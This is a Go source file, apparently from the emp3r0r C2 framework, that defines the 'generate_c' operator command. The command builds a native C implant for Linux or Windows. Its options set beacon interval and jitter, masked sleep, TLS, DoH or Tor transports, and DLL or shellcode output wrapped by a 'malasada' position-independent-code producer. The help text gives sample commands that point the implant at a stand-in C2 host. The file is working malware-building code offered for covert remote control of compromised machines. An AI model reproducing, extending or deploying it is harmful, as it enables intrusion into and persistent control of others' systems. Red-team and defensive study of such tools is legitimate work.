package operator

import (
	"fmt"
	"strings"

	"github.com/carapace-sh/carapace"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/api/client"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/builder"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/detection"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/modules"
	"github.com/jm33-m0/emp3r0r/core/internal/def"
	"github.com/jm33-m0/emp3r0r/core/internal/live"
	"github.com/jm33-m0/emp3r0r/core/lib/logging"
	"github.com/jm33-m0/emp3r0r/core/lib/util"
	"github.com/spf13/cobra"
)

// gen_c_cmd is the C agent's own generator. It is separate from
// `generate` because the C agent has a different target model: --type selects
// the libc ABI and --arch selects a C toolchain target, not a Go payload type.
func gen_c_cmd() *cobra.Command {
	cmd := &cobra.Command{
		Use:     "generate_c",
		GroupID: "agent",
		Short:   "Generate the native C agent",
		Example: "generate_c --type glibc --arch amd64 --cc c2.example.com",
		Long: `Generate the native C agent.

The default http_poll transport dials the plain HTTP listener on --cc-http-port
when --cc is a bare hostname. With an explicit https:// URL it uses TLS through the C2 TLS
frontend or an external TLS front proxy. The default transport is http_raw
(plain HTTP) on Linux and Windows; TLS requires --transport libcurl or
--transport libssl. If the C2
certificate does not cover the new name, the server adds it there and reloads
the certificate for new TLS/QUIC handshakes.

A custom transport uses --c2-channel-mode <name> --allow-custom-transport
--transport <name>. The provider must exist as
core/c_agent/src/transport/transport_<name>.c. Tor is shipped as the reference:
--transport tor with --transport-option socks5=127.0.0.1:9050.

The shellcode format is marked stager-run so stager_linux can bind its sleep
mask; other formats stay standalone.

Windows builds a hosted PE executable or a DLL exporting Run. The DLL entry
blocks for the life of the agent, so the loader must call it on its own thread.
--type, --dynload, --glibc-version and --rvvm are Linux-only and are ignored
for Windows.

Examples:
  generate_c --cc c2.example.com --type glibc --arch amd64
  generate_c --cc c2.example.com --platform windows --arch amd64
  generate_c --cc c2.example.com --platform windows --arch amd64 --format dll
  generate_c --cc https://front.example.com --type glibc --arch amd64 --transport libssl
  generate_c --cc https://c2.example.com:8443 --type glibc --arch amd64 --transport libcurl
  generate_c --cc c2.example.com --interval 60 --jitter 50
  generate_c --cc abcdef.onion:80 --c2-channel-mode tor --allow-custom-transport \
    --transport tor --transport-option socks5=127.0.0.1:9050`,
		Run: CmdGenerateCAgent,
	}

	cmd.Flags().String("platform", builder.CAgentPlatforms[0], fmt.Sprintf("Target platform, available: %v (Windows supports exe and dll)", builder.CAgentPlatforms))
	cmd.Flags().StringP("type", "t", builder.CAgentLibcs[0], fmt.Sprintf("Linux C library variant, available: %v", builder.CAgentLibcs))
	cmd.Flags().StringP("arch", "a", builder.CAgentArches[0], fmt.Sprintf("Target architecture, available: %v", builder.CAgentArches))
	cmd.Flags().String("cc", defaultC2Address(), "C2 hostname, or an explicit http(s) URL for TLS (Required)")
	cmd.Flags().String("cc-http-port", live.RuntimeConfig.CCHTTPPort, "Port for HTTP Polling/Beaconing C2 transport")
	cmd.Flags().String("doh", "", "DNS over HTTPS resolver URL. Example: https://1.1.1.1/dns-query")
	cmd.Flags().String("c2-channel-mode", def.C2ChannelModeDefault, "Agent C2 channel mode; use the provider name for a custom transport")
	cmd.Flags().Bool("allow-custom-transport", false, "Allow --c2-channel-mode and --transport to name a custom C transport provider")
	cmd.Flags().StringSlice("transport-option", nil, "Custom transport option as key=value (repeatable)")

	cmd.Flags().String("crypto", builder.CAgentCryptoProviders[0], fmt.Sprintf("Crypto provider. Available: %v", builder.CAgentCryptoProviders))
	cmd.Flags().String("format", builder.CAgentFormats[0], fmt.Sprintf("Output format, available: %v (Windows supports exe and dll)", builder.CAgentFormats))
	cmd.Flags().String("gzip", builder.CAgentGzipProviders[0], fmt.Sprintf("Compression provider. Available: %v", builder.CAgentGzipProviders))
	cmd.Flags().String("transport", builder.CAgentTransportProviders[0], fmt.Sprintf("Transport provider, available: %v (Windows supports http_raw and libcurl)", builder.CAgentTransportProviders))
	cmd.Flags().String("dynload", builder.CAgentDynloadModes[0], fmt.Sprintf("Linux libc dynamic-loader symbols, available: %v", builder.CAgentDynloadModes))
	cmd.Flags().String("glibc-version", builder.CAgentGlibcVersions[0], fmt.Sprintf("Linux oldest glibc ABI to link against, available: %v", builder.CAgentGlibcVersions))
	cmd.Flags().Bool("bof", true, "Include COFF/BOF support (--bof=false compiles it out)")
	cmd.Flags().Bool("rvvm", true, "Include RISC-V BOF support, Linux only (--rvvm=false compiles it out)")
	cmd.Flags().Int("interval", 60, "C2 beacon interval in seconds")
	cmd.Flags().Int("jitter", 50, "Beacon jitter percentage (0-100); sleeps in [interval*(1-jitter%), interval]")
	cmd.Flags().Int("poll-window", 5, "Seconds to wait for commands after hello before entering masked sleep")
	cmd.Flags().Int("offline-grace", 0, "Seconds a sleeping agent stays listed before removal (0 derives from interval and poll window)")

	addFlagToGroup(cmd, "Target Options", "platform", "type", "arch", "format")
	addFlagToGroup(cmd, "Build Options", "crypto", "gzip", "transport", "dynload", "glibc-version", "bof", "rvvm")
	addFlagToGroup(cmd, "C2 Connectivity Options", "cc", "cc-http-port", "c2-channel-mode", "allow-custom-transport", "transport-option", "doh")
	addFlagToGroup(cmd, "Beaconing Options", "interval", "jitter", "poll-window", "offline-grace")
	groupedFlagHelp(cmd, []string{
		"Target Options",
		"Build Options",
		"C2 Connectivity Options",
		"Beaconing Options",
	})

	cmd.MarkFlagRequired("cc")

	carapace.Gen(cmd).FlagCompletion(carapace.ActionMap{
		"platform":        carapace.ActionValues(builder.CAgentPlatforms...),
		"type":            carapace.ActionValues(builder.CAgentLibcs...),
		"arch":            carapace.ActionValues(builder.CAgentArches...),
		"cc":              carapace.ActionValues(c2AddressCompletions()...),
		"cc-http-port":    carapace.ActionValues(c2PortCompletions()...),
		"doh":             carapace.ActionValues("https://1.1.1.1/dns-query", "https://8.8.8.8/dns-query", "https://9.9.9.9/dns-query"),
		"c2-channel-mode": carapace.ActionValues(def.C2ChannelModePlainHTTP),
		"crypto":          carapace.ActionValues(builder.CAgentCryptoProviders...),
		"format":          carapace.ActionValues(builder.CAgentFormats...),
		"gzip":            carapace.ActionValues(builder.CAgentGzipProviders...),
		"transport":       carapace.ActionValues(builder.CAgentTransportProviders...),
		"dynload":         carapace.ActionValues(builder.CAgentDynloadModes...),
		"glibc-version":   carapace.ActionValues(builder.CAgentGlibcVersions...),
		"interval":        carapace.ActionValues("30", "60", "120", "300"),
		"jitter":          carapace.ActionValues("0", "20", "50"),
		"poll-window":     carapace.ActionValues("1", "5", "10", "30"),
		"offline-grace":   carapace.ActionValues("0", "120", "300", "600"),
	})
	return cmd
}

// CmdGenerateCAgent builds the native C agent. --type is the libc variant and
// --arch is the C toolchain target, so these flags cannot collide with the Go
// agent generator's payload type and Go architecture.
func CmdGenerateCAgent(cmd *cobra.Command, _ []string) {
	platform := flagString(cmd, "platform")
	libc := flagString(cmd, "type")
	crypto := flagString(cmd, "crypto")
	format := flagString(cmd, "format")
	arch := flagString(cmd, "arch")
	glibcVersion := flagString(cmd, "glibc-version")
	rvvm := flagBool(cmd, "rvvm")
	dynload := builder.CAgentDynloadForLibc(libc, flagString(cmd, "dynload"), cmd.Flags().Changed("dynload"))
	if platform == "windows" {
		// Windows has no libc ABI selection, no RV32 runner, and a self-contained
		// default crypto. Only an explicit operator flag overrides those.
		if !cmd.Flags().Changed("type") {
			libc = ""
		}
		if !cmd.Flags().Changed("dynload") {
			dynload = ""
		}
		if !cmd.Flags().Changed("glibc-version") {
			glibcVersion = ""
		}
		if !cmd.Flags().Changed("crypto") {
			crypto = "mbedtls"
		}
		if !cmd.Flags().Changed("format") {
			format = "exe"
		}
		if !cmd.Flags().Changed("arch") {
			arch = "amd64"
		}
		if !cmd.Flags().Changed("rvvm") {
			rvvm = false
		}
	}
	channelMode := flagString(cmd, "c2-channel-mode")
	if channelMode == "" {
		channelMode = def.C2ChannelModeDefault
	}
	allowCustom, _ := cmd.Flags().GetBool("allow-custom-transport")
	transportOptions, err := parseTransportOptions(cmd)
	if err != nil {
		logging.Errorf("Invalid transport option: %v", err)
		return
	}
	provider, err := builder.ResolveCAgentTransport(channelMode, flagString(cmd, "transport"), cmd.Flags().Changed("transport"), allowCustom)
	if err != nil {
		logging.Errorf("Invalid transport: %v", err)
		return
	}
	interval, _ := cmd.Flags().GetInt("interval")
	jitter, _ := cmd.Flags().GetInt("jitter")
	pollWindow, _ := cmd.Flags().GetInt("poll-window")
	offlineGrace, _ := cmd.Flags().GetInt("offline-grace")
	if pollWindow < 1 {
		logging.Errorf("Invalid poll window: must be >= 1 second")
		return
	}
	if offlineGrace < 0 {
		logging.Errorf("Invalid offline grace: must be >= 0 seconds")
		return
	}
	if err := builder.ValidateCAgentPollTiming(interval, jitter); err != nil {
		logging.Errorf("Invalid beacon timing: %v", err)
		return
	}
	requestedShellcode := format == "shellcode"
	providers := builder.CAgentProviders{
		Platform:             platform,
		Crypto:               crypto,
		Gzip:                 flagString(cmd, "gzip"),
		Transport:            provider,
		Dynload:              dynload,
		Glibc:                glibcVersion,
		Libc:                 libc,
		Arch:                 arch,
		Format:               format,
		Bof:                  builder.BoolProvider(flagBool(cmd, "bof")),
		Rvvm:                 builder.BoolProvider(rvvm),
		AllowCustomTransport: allowCustom,
	}
	if providers.Format == "shellcode" {
		providers.Format = "so"
	}
	opts := builder.AgentConfig{
		CCAddress:            getStringOptPtr(cmd, "cc"),
		CCHTTPPort:           getStringOptPtr(cmd, "cc-http-port"),
		DoHServer:            getStringOptPtr(cmd, "doh"),
		C2ChannelMode:        &channelMode,
		AllowCustomTransport: allowCustom,
		TransportOptions:     transportOptions,
		PollInterval:         &interval,
		PollWindow:           &pollWindow,
		OfflineGrace:         &offlineGrace,
		Jitter:               &jitter,
		// shellcode is the artifact stager_linux embeds for a local payload.
		// Mark it so the agent binds the stager mask and identity FDs.
		IsStager: requestedShellcode,
	}

	logging.Infof("Generating C agent in the background; output follows")
	go func() {
		generationMu.Lock()
		defer generationMu.Unlock()

		res, err := builder.GenerateCAgentWorkflow(opts, providers, client.SignAgent)
		if err != nil {
			logging.Errorf("Failed to generate C agent: %v", err)
			return
		}

		if requestedShellcode {
			logging.Successf("Generated C agent shared object: %s (%d bytes)", res.OutputFile, util.FileSize(res.OutputFile))
		} else {
			logging.Successf("Generated C agent: %s (%d bytes)", res.OutputFile, util.FileSize(res.OutputFile))
		}
		if requestedShellcode {
			pic, wrapErr := wrapCAgentWithMalasada(res.OutputFile)
			if wrapErr != nil {
				logging.Errorf("Malasada producer: %v", wrapErr)
			} else {
				logging.Successf("Generated malasada PIC: %s (%d bytes)", pic, util.FileSize(pic))
			}
		}
		logging.Infof("C agent UUID: %s", util.AgentRef(res.AgentUUID))
		logging.Infof("Config payload: %d bytes, encrypted with the C2 MagicString", res.ConfigSize)
		endpoint := builder.CAgentEndpoint(live.RuntimeConfig.CCAddress, live.RuntimeConfig.CCHTTPPort, channelMode)
		logging.Infof("C agent transport: channel=%s transport=%s endpoint=%s",
			channelMode, providers.Transport, endpoint)
		if strings.HasPrefix(endpoint, "https://") && providers.Transport == "http_raw" {
			logging.Warningf("http_raw does not support TLS; use --transport libcurl or --transport libssl")
		}
	}()
}

func flagString(cmd *cobra.Command, name string) string {
	v, _ := cmd.Flags().GetString(name)
	return v
}

func flagBool(cmd *cobra.Command, name string) bool {
	v, _ := cmd.Flags().GetBool(name)
	return v
}

// wrapCAgentWithMalasada runs the installed malasada producer on a C agent
// shared object. The builder owns the agent; the producer owns the PIC wrapper.
func wrapCAgentWithMalasada(soPath string) (string, error) {
	dirs := detection.DefaultLinuxProducerDirs()
	dir := strings.TrimSpace(dirs["malasada"])
	if dir == "" {
		return "", fmt.Errorf("the malasada producer is not installed")
	}
	output := strings.TrimSuffix(soPath, ".so") + ".bin"
	buildLog, err := modules.BuildLocalModuleAt(dir, "malasada", map[string]string{
		"input": soPath, "output": output, "call-export": "main", "compress": "on",
	})
	if err != nil {
		return "", fmt.Errorf("malasada build: %w\n%s", err, lastLogLines(buildLog, 20))
	}
	payloads := detection.ParseGeneratedPayloads(buildLog)
	if len(payloads) == 0 {
		return "", fmt.Errorf("malasada did not report a generated payload")
	}
	return payloads[len(payloads)-1].Path, nil
}
